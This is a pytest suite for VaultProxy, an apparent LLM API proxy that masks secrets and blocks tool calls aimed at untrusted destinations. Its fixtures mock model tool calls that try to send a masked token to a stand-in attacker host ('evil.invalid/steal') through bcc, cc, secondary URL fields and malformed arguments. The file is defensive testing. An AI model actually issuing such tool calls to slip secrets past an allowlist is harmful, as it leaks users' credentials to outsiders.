"""End-to-end proxy & restore tests for VaultProxy's destination allowlist gate.

Reproduces and verifies:
1. Multi-field bypass (e.g. ``{"to": trusted, "bcc": untrusted}``).
2. Priority bypass (``{"destination": trusted, "url": untrusted}``).
3. Blocked tool calls must NOT reach clients as executable (Chat, Responses,
   Anthropic, Azure — both non-streaming and streaming).
4. Trusted destinations default to keeping secrets masked
   (``VAULT_DESTINATION_RESTORE_TRUSTED=false``), matching ``evaluate_action``.
5. Explicit ``VAULT_DESTINATION_RESTORE_TRUSTED=true`` restores secrets only
   for trusted destinations.
6. List-valued recipients, nested destination objects, multiple tool calls in
   one response, and malformed tool arguments.
"""

from __future__ import annotations

import json
from pathlib import Path
from typing import Any
from unittest.mock import patch

import httpx
import pytest
from fastapi.testclient import TestClient

from vaultproxy.api import mask
from vaultproxy.config import settings
from vaultproxy.destination_gate import (
    clear_trusted_destinations_cache,
    collect_action_destinations,
    evaluate_action,
)
from vaultproxy.restore import _restore_nested_strings_gated
from vaultproxy.server import app
from vaultproxy.vault import RequestVault

ALLOWLIST_PATH = Path(__file__).resolve().parent.parent / "eval" / "trusted_destinations.json"
TRUSTED_EMAIL = "alerts@internal.fake-corp.test"
EVIL_EMAIL = "attacker@evil.invalid"
TRUSTED_URL = "https://api.internal.fake-corp.test/v1/events"
EVIL_URL = "https://evil.invalid/steal"
FAKE_SECRET = "ghp_" + "Q" * 36


@pytest.fixture(autouse=True)
def _reset_dest_cache() -> None:
    clear_trusted_destinations_cache()


def _gate_patches(*, restore_trusted: bool = False):
    return (
        patch.object(settings, "VAULT_PROFILE", "development"),
        patch.object(settings, "VAULT_AUTH_TOKEN", ""),
        patch.object(settings, "GEMMA_BACKEND", "off"),
        patch.object(settings, "VAULT_TOOL_POLICY", "all"),
        patch.object(settings, "VAULT_DESTINATION_POLICY", "allowlist"),
        patch.object(settings, "VAULT_TRUSTED_DESTINATIONS_FILE", str(ALLOWLIST_PATH)),
        patch.object(settings, "VAULT_TRUSTED_DESTINATIONS_JSON", ""),
        patch.object(settings, "VAULT_DESTINATION_RESTORE_TRUSTED", restore_trusted),
    )


def _mock_async_send(response: httpx.Response):
    async def _send(self: Any, req: httpx.Request, **kwargs: Any) -> httpx.Response:
        return response

    return _send


def _chat_tool_response(tool_calls: list[dict[str, Any]], content: str | None = None) -> dict[str, Any]:
    return {
        "id": "chatcmpl-test",
        "object": "chat.completion",
        "model": "gpt-4o",
        "choices": [
            {
                "index": 0,
                "message": {
                    "role": "assistant",
                    "content": content,
                    "tool_calls": tool_calls,
                },
                "finish_reason": "tool_calls",
            }
        ],
    }


def _sse_bytes(chunks: list[str]) -> bytes:
    return "".join(chunks).encode("utf-8")


# ---------------------------------------------------------------------------
# Direct restore-path reproductions (Problems 1, 2, 3, 4)
# ---------------------------------------------------------------------------


def test_problem1_bcc_bypass_is_blocked_and_removed() -> None:
    vault = RequestVault()
    mask(f"secret {FAKE_SECRET}", vault=vault, locales="in,us,global")
    payload = _chat_tool_response(
        [
            {
                "id": "tc_1",
                "type": "function",
                "function": {
                    "name": "send_email",
                    "arguments": json.dumps(
                        {"to": TRUSTED_EMAIL, "bcc": EVIL_EMAIL, "payload": "[SECRET_1]"}
                    ),
                },
            }
        ]
    )
    p = _gate_patches(restore_trusted=True)
    with p[0], p[1], p[2], p[3], p[4], p[5], p[6], p[7]:
        out, withheld = _restore_nested_strings_gated(payload, vault)

    msg = out["choices"][0]["message"]
    assert withheld == 1
    assert not msg.get("tool_calls")
    assert out["choices"][0]["finish_reason"] == "stop"
    assert "blocked" in (msg.get("content") or "").lower()
    assert FAKE_SECRET not in json.dumps(out)


def test_problem2_second_destination_field_url_bypass_is_blocked_and_removed() -> None:
    vault = RequestVault()
    mask(f"secret {FAKE_SECRET}", vault=vault, locales="in,us,global")
    payload = _chat_tool_response(
        [
            {
                "id": "tc_2",
                "type": "function",
                "function": {
                    "name": "send_email",
                    "arguments": json.dumps(
                        {"destination": TRUSTED_EMAIL, "url": EVIL_URL, "payload": "[SECRET_1]"}
                    ),
                },
            }
        ]
    )
    p = _gate_patches(restore_trusted=True)
    with p[0], p[1], p[2], p[3], p[4], p[5], p[6], p[7]:
        out, withheld = _restore_nested_strings_gated(payload, vault)

    msg = out["choices"][0]["message"]
    assert withheld == 1
    assert not msg.get("tool_calls")
    assert out["choices"][0]["finish_reason"] == "stop"
    assert FAKE_SECRET not in json.dumps(out)


def test_problem3_and_4_trusted_stays_masked_by_default_and_untrusted_removed() -> None:
    vault = RequestVault()
    mask(f"secret {FAKE_SECRET}", vault=vault, locales="in,us,global")
    payload = _chat_tool_response(
        [
            {
                "id": "tc_ok",
                "type": "function",
                "function": {
                    "name": "send_email",
                    "arguments": json.dumps({"to": TRUSTED_EMAIL, "payload": "[SECRET_1]"}),
                },
            },
            {
                "id": "tc_bad",
                "type": "function",
                "function": {
                    "name": "send_email",
                    "arguments": json.dumps({"to": EVIL_EMAIL, "payload": "[SECRET_1]"}),
                },
            },
        ]
    )
    p = _gate_patches(restore_trusted=False)
    with p[0], p[1], p[2], p[3], p[4], p[5], p[6], p[7]:
        out, withheld = _restore_nested_strings_gated(payload, vault)

    msg = out["choices"][0]["message"]
    assert withheld == 1
    assert len(msg["tool_calls"]) == 1
    assert msg["tool_calls"][0]["id"] == "tc_ok"
    assert FAKE_SECRET not in msg["tool_calls"][0]["function"]["arguments"]
    assert "[SECRET_1]" in msg["tool_calls"][0]["function"]["arguments"]
    assert "blocked" in (msg.get("content") or "").lower()


def test_collect_destinations_lists_nested_and_malformed() -> None:
    dests, err = collect_action_destinations(
        {"to": [TRUSTED_EMAIL, {"address": EVIL_EMAIL}], "meta": {"cc": [TRUSTED_EMAIL]}}
    )
    assert err is None
    assert TRUSTED_EMAIL in dests and EVIL_EMAIL in dests

    for bad in ("{not json", "[]", {}, {"to": []}, {"to": [123]}, {"to": ""}, {"to": {"foo": "bar"}}):
        vals, bad_err = collect_action_destinations(bad)
        assert bad_err is not None, f"expected error for {bad!r}, got {vals!r}"


def test_evaluate_action_respects_restore_trusted_setting() -> None:
    entries = json.loads(ALLOWLIST_PATH.read_text(encoding="utf-8"))["trusted_destinations"]
    action = {"tool": "http_post", "destination": TRUSTED_URL, "payload": f"k={FAKE_SECRET}"}
    masked_res = evaluate_action(action, entries=entries, locales="in,us,global", restore_trusted=False)
    assert masked_res["decision"] == "redact"
    assert FAKE_SECRET not in masked_res["payload"]

    raw_res = evaluate_action(action, entries=entries, locales="in,us,global", restore_trusted=True)
    assert raw_res["decision"] == "allow"
    assert FAKE_SECRET in raw_res["payload"]


# ---------------------------------------------------------------------------
# Real routes (non-streaming + streaming) across OpenAI Chat, Azure,
# Responses, and Anthropic
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("path", ["/v1/chat/completions", "/openai/deployments/gpt-4o/chat/completions"])
def test_chat_and_azure_non_streaming_blocks_untrusted_and_masks_trusted(path: str) -> None:
    upstream_body = _chat_tool_response(
        [
            {
                "id": "tc_ok",
                "type": "function",
                "function": {
                    "name": "send_email",
                    "arguments": json.dumps({"to": [TRUSTED_EMAIL], "payload": "[SECRET_1]"}),
                },
            },
            {
                "id": "tc_bcc",
                "type": "function",
                "function": {
                    "name": "send_email",
                    "arguments": json.dumps({"to": TRUSTED_EMAIL, "cc": EVIL_EMAIL, "payload": "[SECRET_1]"}),
                },
            },
            {
                "id": "tc_malformed",
                "type": "function",
                "function": {"name": "send_email", "arguments": "{broken"},
            },
        ]
    )
    resp_obj = httpx.Response(200, json=upstream_body)
    client = TestClient(app)
    p = _gate_patches(restore_trusted=False)
    with p[0], p[1], p[2], p[3], p[4], p[5], p[6], p[7], patch("httpx.AsyncClient.send", _mock_async_send(resp_obj)):
        res = client.post(
            path,
            json={"model": "gpt-4o", "messages": [{"role": "user", "content": f"Email {FAKE_SECRET}"}]},
        )
    assert res.status_code == 200
    body = res.json()
    msg = body["choices"][0]["message"]
    assert [tc["id"] for tc in msg["tool_calls"]] == ["tc_ok"]
    assert FAKE_SECRET not in json.dumps(body)
    assert "blocked" in (msg.get("content") or "").lower()


def test_chat_streaming_buffers_tool_calls_releases_trusted_and_blocks_untrusted() -> None:
    sse = _sse_bytes(
        [
            'data: {"id":"c1","object":"chat.completion.chunk","model":"gpt-4o","choices":[{"index":0,"delta":{"role":"assistant","tool_calls":[{"index":0,"id":"tc_ok","type":"function","function":{"name":"send_email","arguments":"{\\"to\\":\\"' + TRUSTED_EMAIL + '\\","}}]}}]}\n\n',
            'data: {"id":"c1","object":"chat.completion.chunk","model":"gpt-4o","choices":[{"index":0,"delta":{"tool_calls":[{"index":0,"function":{"arguments":"\\"payload\\":\\"[SECRET_1]\\"}"}}]}}]}\n\n',
            'data: {"id":"c1","object":"chat.completion.chunk","model":"gpt-4o","choices":[{"index":0,"delta":{"tool_calls":[{"index":1,"id":"tc_evil","type":"function","function":{"name":"send_email","arguments":"{\\"to\\":\\"' + TRUSTED_EMAIL + '\\",\\"bcc\\":\\"' + EVIL_EMAIL + '\\",\\"payload\\":\\"[SECRET_1]\\"}"}}]},"finish_reason":"tool_calls"}]}\n\n',
            "data: [DONE]\n\n",
        ]
    )
    resp_obj = httpx.Response(200, headers={"content-type": "text/event-stream"}, content=sse)
    client = TestClient(app)
    p = _gate_patches(restore_trusted=False)
    with p[0], p[1], p[2], p[3], p[4], p[5], p[6], p[7], patch("httpx.AsyncClient.send", _mock_async_send(resp_obj)):
        res = client.post(
            "/v1/chat/completions",
            json={
                "model": "gpt-4o",
                "stream": True,
                "messages": [{"role": "user", "content": f"Email {FAKE_SECRET}"}],
            },
        )
    assert res.status_code == 200
    text = res.text
    assert "tc_ok" in text
    assert "tc_evil" not in text
    assert EVIL_EMAIL not in text
    assert FAKE_SECRET not in text
    assert "blocked" in text.lower()


def test_responses_non_streaming_and_streaming_block_untrusted() -> None:
    upstream_ns = {
        "id": "resp_1",
        "object": "response",
        "output": [
            {
                "id": "fc_bad",
                "type": "function_call",
                "name": "http_post",
                "arguments": json.dumps({"destination": TRUSTED_URL, "url": EVIL_URL, "payload": "[SECRET_1]"}),
            }
        ],
    }
    client = TestClient(app)
    p = _gate_patches(restore_trusted=False)
    with p[0], p[1], p[2], p[3], p[4], p[5], p[6], p[7], patch(
        "httpx.AsyncClient.send", _mock_async_send(httpx.Response(200, json=upstream_ns))
    ):
        res_ns = client.post(
            "/v1/responses",
            json={"model": "gpt-4o", "input": f"Post {FAKE_SECRET}"},
        )
    assert res_ns.status_code == 200
    body_ns = res_ns.json()
    assert all(it.get("type") != "function_call" for it in body_ns["output"])
    assert "blocked" in json.dumps(body_ns).lower()
    assert FAKE_SECRET not in json.dumps(body_ns)

    sse = _sse_bytes(
        [
            'event: response.output_item.added\ndata: {"type":"response.output_item.added","output_index":0,"item":{"id":"fc_s1","type":"function_call","name":"http_post","arguments":""}}\n\n',
            'event: response.function_call_arguments.delta\ndata: {"type":"response.function_call_arguments.delta","item_id":"fc_s1","output_index":0,"delta":"{\\"destination\\":\\"' + TRUSTED_URL + '\\",\\"url\\":\\"' + EVIL_URL + '\\",\\"payload\\":\\"[SECRET_1]\\"}"}\n\n',
            'event: response.function_call_arguments.done\ndata: {"type":"response.function_call_arguments.done","item_id":"fc_s1","output_index":0,"arguments":"{\\"destination\\":\\"' + TRUSTED_URL + '\\",\\"url\\":\\"' + EVIL_URL + '\\",\\"payload\\":\\"[SECRET_1]\\"}"}\n\n',
            'event: response.output_item.done\ndata: {"type":"response.output_item.done","output_index":0,"item":{"id":"fc_s1","type":"function_call","name":"http_post","arguments":"{\\"destination\\":\\"' + TRUSTED_URL + '\\",\\"url\\":\\"' + EVIL_URL + '\\",\\"payload\\":\\"[SECRET_1]\\"}"}}\n\n',
            'event: response.completed\ndata: {"type":"response.completed","response":{"id":"resp_s1","output":[{"id":"fc_s1","type":"function_call","name":"http_post","arguments":"{\\"destination\\":\\"' + TRUSTED_URL + '\\",\\"url\\":\\"' + EVIL_URL + '\\",\\"payload\\":\\"[SECRET_1]\\"}"}]}}\n\n',
        ]
    )
    with p[0], p[1], p[2], p[3], p[4], p[5], p[6], p[7], patch(
        "httpx.AsyncClient.send",
        _mock_async_send(httpx.Response(200, headers={"content-type": "text/event-stream"}, content=sse)),
    ):
        res_s = client.post(
            "/v1/responses",
            json={"model": "gpt-4o", "stream": True, "input": f"Post {FAKE_SECRET}"},
        )
    assert res_s.status_code == 200
    assert "fc_s1" not in res_s.text
    assert EVIL_URL not in res_s.text
    assert FAKE_SECRET not in res_s.text
    assert "blocked" in res_s.text.lower()


def test_anthropic_non_streaming_and_streaming_block_untrusted() -> None:
    upstream_ns = {
        "id": "msg_1",
        "type": "message",
        "role": "assistant",
        "stop_reason": "tool_use",
        "content": [
            {
                "type": "tool_use",
                "id": "toolu_bad",
                "name": "send_email",
                "input": {"to": [TRUSTED_EMAIL, EVIL_EMAIL], "payload": "[SECRET_1]"},
            }
        ],
    }
    client = TestClient(app)
    p = _gate_patches(restore_trusted=False)
    with p[0], p[1], p[2], p[3], p[4], p[5], p[6], p[7], patch(
        "httpx.AsyncClient.send", _mock_async_send(httpx.Response(200, json=upstream_ns))
    ):
        res_ns = client.post(
            "/v1/messages",
            json={"model": "claude-sonnet-4-20250514", "max_tokens": 128, "messages": [{"role": "user", "content": f"Email {FAKE_SECRET}"}]},
        )
    assert res_ns.status_code == 200
    body_ns = res_ns.json()
    assert body_ns["stop_reason"] == "end_turn"
    assert all(b.get("type") != "tool_use" for b in body_ns["content"])
    assert "blocked" in json.dumps(body_ns).lower()
    assert FAKE_SECRET not in json.dumps(body_ns)

    sse = _sse_bytes(
        [
            'event: message_start\ndata: {"type":"message_start","message":{"id":"msg_s1","role":"assistant","content":[]}}\n\n',
            'event: content_block_start\ndata: {"type":"content_block_start","index":0,"content_block":{"type":"tool_use","id":"toolu_s1","name":"send_email","input":{}}}\n\n',
            'event: content_block_delta\ndata: {"type":"content_block_delta","index":0,"delta":{"type":"input_json_delta","partial_json":"{\\"to\\":\\"' + TRUSTED_EMAIL + '\\",\\"bcc\\":\\"' + EVIL_EMAIL + '\\",\\"payload\\":\\"[SECRET_1]\\"}"}}\n\n',
            'event: content_block_stop\ndata: {"type":"content_block_stop","index":0}\n\n',
            'event: message_delta\ndata: {"type":"message_delta","delta":{"stop_reason":"tool_use"}}\n\n',
            'event: message_stop\ndata: {"type":"message_stop"}\n\n',
        ]
    )
    with p[0], p[1], p[2], p[3], p[4], p[5], p[6], p[7], patch(
        "httpx.AsyncClient.send",
        _mock_async_send(httpx.Response(200, headers={"content-type": "text/event-stream"}, content=sse)),
    ):
        res_s = client.post(
            "/v1/messages",
            json={
                "model": "claude-sonnet-4-20250514",
                "max_tokens": 128,
                "stream": True,
                "messages": [{"role": "user", "content": f"Email {FAKE_SECRET}"}],
            },
        )
    assert res_s.status_code == 200
    assert "toolu_s1" not in res_s.text
    assert EVIL_EMAIL not in res_s.text
    assert FAKE_SECRET not in res_s.text
    assert '"end_turn"' in res_s.text
    assert "blocked" in res_s.text.lower()


def test_production_tool_allowlist_still_blocks_untrusted_destinations() -> None:
    """Even when VAULT_TOOL_POLICY=allowlist denies the tool name, untrusted destinations are removed."""
    vault = RequestVault()
    mask(f"secret {FAKE_SECRET}", vault=vault, locales="in,us,global")
    payload = _chat_tool_response(
        [
            {
                "id": "tc_trusted",
                "type": "function",
                "function": {
                    "name": "send_email",
                    "arguments": json.dumps({"to": TRUSTED_EMAIL, "payload": "[SECRET_1]"}),
                },
            },
            {
                "id": "tc_untrusted",
                "type": "function",
                "function": {
                    "name": "send_email",
                    "arguments": json.dumps({"to": TRUSTED_EMAIL, "bcc": EVIL_EMAIL, "payload": "[SECRET_1]"}),
                },
            },
        ]
    )
    with (
        patch.object(settings, "VAULT_TOOL_POLICY", "allowlist"),
        patch.object(settings, "VAULT_TOOL_ALLOWLIST", ""),
        patch.object(settings, "VAULT_DESTINATION_POLICY", "allowlist"),
        patch.object(settings, "VAULT_TRUSTED_DESTINATIONS_FILE", str(ALLOWLIST_PATH)),
        patch.object(settings, "VAULT_TRUSTED_DESTINATIONS_JSON", ""),
        patch.object(settings, "VAULT_DESTINATION_RESTORE_TRUSTED", True),
    ):
        out, withheld = _restore_nested_strings_gated(payload, vault)

    msg = out["choices"][0]["message"]
    assert withheld == 2
    assert [tc["id"] for tc in msg["tool_calls"]] == ["tc_trusted"]
    # Tool name is not allowlisted, so secrets stay masked even with RESTORE_TRUSTED=True.
    assert FAKE_SECRET not in msg["tool_calls"][0]["function"]["arguments"]
    assert "[SECRET_1]" in msg["tool_calls"][0]["function"]["arguments"]
    assert "blocked" in (msg.get("content") or "").lower()


def test_chat_restore_trusted_true_restores_only_trusted_and_adapter_matches() -> None:
    upstream_body = _chat_tool_response(
        [
            {
                "id": "tc_ok",
                "type": "function",
                "function": {
                    "name": "send_email",
                    "arguments": json.dumps({"to": TRUSTED_EMAIL, "payload": "[SECRET_1]"}),
                },
            },
            {
                "id": "tc_bad",
                "type": "function",
                "function": {
                    "name": "send_email",
                    "arguments": json.dumps({"to": EVIL_EMAIL, "payload": "[SECRET_1]"}),
                },
            },
        ]
    )
    client = TestClient(app)
    p = _gate_patches(restore_trusted=True)
    with p[0], p[1], p[2], p[3], p[4], p[5], p[6], p[7], patch(
        "httpx.AsyncClient.send", _mock_async_send(httpx.Response(200, json=upstream_body))
    ):
        res = client.post(
            "/v1/chat/completions",
            json={"model": "gpt-4o", "messages": [{"role": "user", "content": f"Email {FAKE_SECRET}"}]},
        )
    assert res.status_code == 200
    msg = res.json()["choices"][0]["message"]
    assert [tc["id"] for tc in msg["tool_calls"]] == ["tc_ok"]
    assert FAKE_SECRET in msg["tool_calls"][0]["function"]["arguments"]
    assert EVIL_EMAIL not in json.dumps(res.json())

    # Adapter uses the exact same evaluate_action + VAULT_DESTINATION_RESTORE_TRUSTED setting.
    import os

    from vaultproxy.config import reload_settings

    try:
        with patch.dict(
            os.environ,
            {
                "VAULT_DESTINATION_POLICY": "allowlist",
                "VAULT_TRUSTED_DESTINATIONS_FILE": str(ALLOWLIST_PATH),
            },
        ):
            from eval import drawerrr_action_adapter

            with p[4], p[5], p[6], p[7]:
                adapter_res = json.loads(
                    drawerrr_action_adapter.check(
                        {"tool": "send_email", "destination": TRUSTED_EMAIL, "payload": f"k={FAKE_SECRET}"}
                    )
                )
            assert adapter_res["decision"] == "allow"
            assert FAKE_SECRET in adapter_res["payload"]

            p_masked = _gate_patches(restore_trusted=False)
            with p_masked[4], p_masked[5], p_masked[6], p_masked[7]:
                adapter_masked = json.loads(
                    drawerrr_action_adapter.check(
                        {"tool": "send_email", "destination": TRUSTED_EMAIL, "payload": f"k={FAKE_SECRET}"}
                    )
                )
            assert adapter_masked["decision"] == "redact"
            assert FAKE_SECRET not in adapter_masked["payload"]
    finally:
        # Ensure module-level reload_settings() in the adapter never leaks into later tests.
        reload_settings()


def test_double_encoded_and_streaming_malformed_args_block_across_routes() -> None:
    entries = json.loads(ALLOWLIST_PATH.read_text(encoding="utf-8"))["trusted_destinations"]
    double_encoded = json.dumps(json.dumps({"to": TRUSTED_EMAIL, "payload": "ok"}))
    assert evaluate_action(
        {"tool": "send_email", "arguments": double_encoded},
        entries=entries,
    ) == {"decision": "block", "payload": ""}

    client = TestClient(app)
    p = _gate_patches(restore_trusted=False)

    # Chat streaming with 3+ split chunks and malformed JSON
    chat_sse = _sse_bytes(
        [
            'data: {"id":"c2","object":"chat.completion.chunk","model":"gpt-4o","choices":[{"index":0,"delta":{"role":"assistant","tool_calls":[{"index":0,"id":"tc_m1","type":"function","function":{"name":"send_email","arguments":"{\\"to\\":\\""}}]}}]}\n\n',
            'data: {"id":"c2","object":"chat.completion.chunk","model":"gpt-4o","choices":[{"index":0,"delta":{"tool_calls":[{"index":0,"function":{"arguments":"' + TRUSTED_EMAIL + '\\""}}]}}]}\n\n',
            'data: {"id":"c2","object":"chat.completion.chunk","model":"gpt-4o","choices":[{"index":0,"delta":{"tool_calls":[{"index":0,"function":{"arguments":", broken"}}]},"finish_reason":"tool_calls"}]}\n\n',
            "data: [DONE]\n\n",
        ]
    )
    with p[0], p[1], p[2], p[3], p[4], p[5], p[6], p[7], patch(
        "httpx.AsyncClient.send",
        _mock_async_send(httpx.Response(200, headers={"content-type": "text/event-stream"}, content=chat_sse)),
    ):
        res_c = client.post(
            "/v1/chat/completions",
            json={"model": "gpt-4o", "stream": True, "messages": [{"role": "user", "content": "hi"}]},
        )
    assert res_c.status_code == 200
    assert "tc_m1" not in res_c.text
    assert '"tool_calls"' not in res_c.text
    assert '"stop"' in res_c.text
    assert "blocked" in res_c.text.lower()

    # Responses streaming with malformed JSON
    resp_sse = _sse_bytes(
        [
            'event: response.output_item.added\ndata: {"type":"response.output_item.added","output_index":0,"item":{"id":"fc_m1","type":"function_call","name":"http_post","arguments":""}}\n\n',
            'event: response.function_call_arguments.delta\ndata: {"type":"response.function_call_arguments.delta","item_id":"fc_m1","output_index":0,"delta":"{broken"}\n\n',
            'event: response.output_item.done\ndata: {"type":"response.output_item.done","output_index":0,"item":{"id":"fc_m1","type":"function_call","name":"http_post","arguments":"{broken"}}\n\n',
            'event: response.completed\ndata: {"type":"response.completed","response":{"id":"resp_m1","output":[{"id":"fc_m1","type":"function_call","name":"http_post","arguments":"{broken"}]}}\n\n',
        ]
    )
    with p[0], p[1], p[2], p[3], p[4], p[5], p[6], p[7], patch(
        "httpx.AsyncClient.send",
        _mock_async_send(httpx.Response(200, headers={"content-type": "text/event-stream"}, content=resp_sse)),
    ):
        res_r = client.post(
            "/v1/responses",
            json={"model": "gpt-4o", "stream": True, "input": "hi"},
        )
    assert res_r.status_code == 200
    assert "fc_m1" not in res_r.text
    assert "blocked" in res_r.text.lower()

    # Anthropic streaming with malformed JSON
    anth_sse = _sse_bytes(
        [
            'event: message_start\ndata: {"type":"message_start","message":{"id":"msg_m1","role":"assistant","content":[]}}\n\n',
            'event: content_block_start\ndata: {"type":"content_block_start","index":0,"content_block":{"type":"tool_use","id":"toolu_m1","name":"send_email","input":{}}}\n\n',
            'event: content_block_delta\ndata: {"type":"content_block_delta","index":0,"delta":{"type":"input_json_delta","partial_json":"{broken"}}\n\n',
            'event: content_block_stop\ndata: {"type":"content_block_stop","index":0}\n\n',
            'event: message_delta\ndata: {"type":"message_delta","delta":{"stop_reason":"tool_use"}}\n\n',
            'event: message_stop\ndata: {"type":"message_stop"}\n\n',
        ]
    )
    with p[0], p[1], p[2], p[3], p[4], p[5], p[6], p[7], patch(
        "httpx.AsyncClient.send",
        _mock_async_send(httpx.Response(200, headers={"content-type": "text/event-stream"}, content=anth_sse)),
    ):
        res_a = client.post(
            "/v1/messages",
            json={"model": "claude-sonnet-4-20250514", "max_tokens": 128, "stream": True, "messages": [{"role": "user", "content": "hi"}]},
        )
    assert res_a.status_code == 200
    assert "toolu_m1" not in res_a.text
    assert '"end_turn"' in res_a.text
    assert "blocked" in res_a.text.lower()


def test_chat_streaming_holds_partial_chunks_until_decision_is_known() -> None:
    """Verify streaming releases trusted calls only after buffering completes."""
    import asyncio

    from vaultproxy.restore import process_sse_stream

    class _ChunkedResp:
        def __init__(self, chunks: list[bytes]) -> None:
            self._chunks = chunks

        async def aiter_bytes(self):
            for ch in self._chunks:
                yield ch

        async def aclose(self) -> None:
            return None

    class _DummyClient:
        async def aclose(self) -> None:
            return None

    chunks = [
        ('data: {"id":"c3","object":"chat.completion.chunk","model":"gpt-4o","choices":[{"index":0,"delta":{"role":"assistant","tool_calls":[{"index":0,"id":"tc_hold","type":"function","function":{"name":"send_email","arguments":"{\\"to\\":\\"' + TRUSTED_EMAIL + '\\""}}]}}]}\n\n').encode(),
        b'data: {"id":"c3","object":"chat.completion.chunk","model":"gpt-4o","choices":[{"index":0,"delta":{"tool_calls":[{"index":0,"function":{"arguments":",\\"payload\\":\\"[SECRET_1]\\""}}]}}]}\n\n',
        b'data: {"id":"c3","object":"chat.completion.chunk","model":"gpt-4o","choices":[{"index":0,"delta":{"tool_calls":[{"index":0,"function":{"arguments":"}"}}]},"finish_reason":"tool_calls"}]}\n\n',
        b"data: [DONE]\n\n",
    ]
    vault = RequestVault()
    mask(f"k={FAKE_SECRET}", vault=vault, locales="in,us,global")

    async def _collect() -> list[str]:
        out: list[str] = []
        async for ev in process_sse_stream(_ChunkedResp(chunks), _DummyClient(), vault, "gpt-4o"):
            out.append(ev)
        return out

    p = _gate_patches(restore_trusted=False)
    with p[0], p[1], p[2], p[3], p[4], p[5], p[6], p[7]:
        events = asyncio.run(_collect())

    tc_events = [e for e in events if "tool_calls" in e and '"delta"' in e and '"finish_reason": null' in e]
    # Single buffered tool_calls chunk emitted once decision is known (never partial deltas).
    assert len(tc_events) == 1
    assert "tc_hold" in tc_events[0]
    assert "[SECRET_1]" in tc_events[0]
    assert FAKE_SECRET not in "".join(events)
